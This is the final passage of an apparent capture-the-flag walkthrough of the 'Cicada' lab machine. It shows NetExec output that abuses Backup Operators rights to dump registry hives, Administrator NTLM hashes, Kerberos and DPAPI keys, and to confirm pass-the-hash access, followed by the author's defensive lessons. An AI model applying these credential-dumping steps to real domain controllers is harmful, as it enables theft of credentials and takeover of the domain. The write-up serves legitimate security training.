SMB         10.129.231.149  445    CICADA-DC        [+] File "SAM_kEIewNzV" was downloaded to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SAM"
SMB         10.129.231.149  445    CICADA-DC        [*] Copying "SECURITY_kEIewNzV" to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SECURITY"
SMB         10.129.231.149  445    CICADA-DC        [+] File "SECURITY_kEIewNzV" was downloaded to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SECURITY"
SMB         10.129.231.149  445    CICADA-DC        [*] Copying "SYSTEM_kEIewNzV" to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SYSTEM"
SMB         10.129.231.149  445    CICADA-DC        [+] File "SYSTEM_kEIewNzV" was downloaded to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SYSTEM"
BACKUP_O... 10.129.231.149  445    CICADA-DC        Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
BACKUP_O... 10.129.231.149  445    CICADA-DC        Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.129.231.149  445    CICADA-DC        DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.129.231.149  445    CICADA-DC        CICADA\CICADA-DC$:aes256-cts-hmac-sha1-96:927c80eadcc156ecbd4cb320263b6b1abf3b30327549b6cc9ce36513c83164b3
BACKUP_O... 10.129.231.149  445    CICADA-DC        CICADA\CICADA-DC$:aes128-cts-hmac-sha1-96:de29692730025f0a64cc3df3cba86e51
BACKUP_O... 10.129.231.149  445    CICADA-DC        CICADA\CICADA-DC$:des-cbc-md5:076efb4f6de99443
BACKUP_O... 10.129.231.149  445    CICADA-DC        dpapi_machinekey:0x0e3d4a419282c47327eb03989632b3bef8998f71
dpapi_userkey:0x4bb80d985193ae360a4d97f3ca06350b02549fbb
BACKUP_O... 10.129.231.149  445    CICADA-DC        NL$KM:cc1501f764391e7a5e538cc174e62b01369b50b8d07223d9b6c56e922f5708d81eba8e8123250327364c19b496cd251f8ff97f5d71e66e8cffcbeb5e4ea4e696
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\Administrator:2b87e7c93a3e8a0ea4a581937016f341 (Pwn3d!)
BACKUP_O... 10.129.231.149  445    CICADA-DC        [*] Dumping NTDS...
SMB         10.129.231.149  445    CICADA-DC        [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.129.231.149  445    CICADA-DC        [-] Could not connect: timed out
BACKUP_O... 10.129.231.149  445    CICADA-DC        [*] Cleaning dump with user Administrator and hash 2b87e7c93a3e8a0ea4a581937016f341 on domain cicada.htb
BACKUP_O... 10.129.231.149  445    CICADA-DC        [*] Successfully deleted dump files !
```

![NetExec backup_operator module dumping the hashes in one command](images/cicada/19-backup-operator-module.png)

Same Administrator hash, and the module even re-authenticates with it to confirm the `(Pwn3d!)`. Its follow-on attempt to dump the full NTDS timed out on me, but that didn't matter in the slightest — I already had the admin hash and a shell. It's a nice reminder that there's almost always more than one road to the same place.

## Wrapping up

And that's Cicada done. Looking back, what makes this box such a good teacher is that every single step came from someone trusting the wrong place with a secret. An anonymous share handed out the default password, a user wrote his own password into his account description, a backup script left credentials hardcoded in cleartext, and a non-admin account was dropped into Backup Operators on a domain controller. None of it needed a memory-corruption exploit or a clever 0-day — just patient enumeration and knowing where AD tends to leak. If you take one defensive lesson away from it, make it this: kill anonymous SMB access, never store passwords in reusable AD attributes or scripts, enforce password changes on first logon, and treat Backup Operators as Tier-0, because on a DC it's Domain Admin wearing a different hat.

Thanks for reading, and if this walkthrough helped you, I hope it makes your own run at Cicada a little smoother. Happy hacking!

If you want to follow more of my work or reach out, you can find me here:

- **GitHub:** [github.com/7anF](https://github.com/7anF)
- **LinkedIn:** [linkedin.com/in/ahmad-hanafiah](https://www.linkedin.com/in/ahmad-hanafiah)

*— 7anF*
